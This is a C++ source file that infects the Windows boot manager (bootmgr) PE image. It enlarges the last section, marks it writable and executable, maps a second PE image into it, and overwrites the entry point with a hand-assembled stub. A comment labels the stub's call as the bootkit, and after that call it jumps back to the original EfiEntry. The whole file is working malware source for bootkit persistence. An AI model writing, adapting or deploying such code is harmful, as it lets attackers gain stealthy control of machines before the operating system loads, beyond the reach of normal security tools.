#include <stl/align.hpp>

#define DWORD2BYTES(Val) (BYTE)(Val), (BYTE)(Val >> 8), (BYTE)(Val >> 16), (BYTE)(Val >> 24) //TODO Fix

auto pe_add_sect(pv image, u32 raw_size, u32 new_sect_sz, u32& real_raw_size)
{
	pe_file image_pe(image);

	//create new sect
	auto sect_id = image_pe.nt_hdr64->FileHeader.NumberOfSections - 1;
	auto cur_sect_ptr = image_pe.get_sect(sect_id).first;
	auto& last_sect = *cur_sect_ptr;

	//set new section info
	u32 va_off{};
	auto real_sect_va_size = falign(max(last_sect.Misc.VirtualSize, last_sect.SizeOfRawData), 0x1000);
	va_off = real_sect_va_size;
	real_sect_va_size += falign(new_sect_sz, 0x1000);
	
	//recopy sect
	auto new_raw_off = falign(real_raw_size, 0x1000);
	auto new_raw_ptr = (pb)image + new_raw_off;
	auto old_raw_ptr = (pb)image + last_sect.PointerToRawData;
	__memcpy(new_raw_ptr, old_raw_ptr, last_sect.SizeOfRawData);

	//set new sect pos & size
	last_sect.PointerToRawData = new_raw_off;
	last_sect.Misc.VirtualSize = last_sect.SizeOfRawData = real_sect_va_size;

	//fix sect mem attributes
	last_sect.Characteristics |= IMAGE_SCN_MEM_WRITE;
	last_sect.Characteristics |= IMAGE_SCN_MEM_EXECUTE;

	//set dest file new size
	real_raw_size = new_raw_off + real_sect_va_size;

	//set new image va size
	image_pe.nt_hdr64->OptionalHeader.SizeOfImage = last_sect.VirtualAddress + last_sect.Misc.VirtualSize;

	//fix relocs dirrectory
	//image_pe.get_data_dir(IMAGE_DIRECTORY_ENTRY_BASERELOC)->VirtualAddress = new_raw_off;

	//added section -> raw ptr, va addr(in cur module)
	return std::pair<pb, u32>((pb)image + new_raw_off + va_off, last_sect.VirtualAddress + va_off);
}

void pe_map_to_sect(pv bootmgr_raw_img, u32 new_sect_rva, pv sect_raw_ptr, pe_file* add_pe_img)
{
	auto bootmgr_pe_img = pe_file(bootmgr_raw_img);

	//copy section to added sect
	for (int i = 0; i < add_pe_img->sect_cnt; ++i) {
		auto cur_sect = add_pe_img->get_sect(i);
		if (auto copy_sz = cur_sect.first->SizeOfRawData) {
			const auto va_addr = (pb)sect_raw_ptr + cur_sect.second.va;
			__memcpy(va_addr, cur_sect.second.raw_ptr, copy_sz);
		}
	}

	//make & set new ep
	auto new_ep_instr = (i32)new_sect_rva + add_pe_img->nt_hdr64->OptionalHeader.AddressOfEntryPoint - (new_sect_rva + 11);
	auto old_ep_instr = (i32)bootmgr_pe_img.nt_hdr64->OptionalHeader.AddressOfEntryPoint - (new_sect_rva + 22);

	u8 new_ep[] = {
		0x51,							 //push rcx
		0x52,							 //push rdx
		0x48, 0x83, 0xEC, 0x28,			 //sub rsp, 0x28

		0xE8, DWORD2BYTES(new_ep_instr), //call new_ep (bootkit)

		0x48, 0x83, 0xC4, 0x28,			 //add rsp, 0x28
		0x5A,							 //pop rdx
		0x59,							 //pop rcx

		0xE9, DWORD2BYTES(old_ep_instr), //jmp org_ep (EfiEntry)
	};

	__memcpy(sect_raw_ptr, new_ep, sizeof(new_ep));
	bootmgr_pe_img.nt_hdr64->OptionalHeader.AddressOfEntryPoint = new_sect_rva;
}

#undef DWORD2BYTES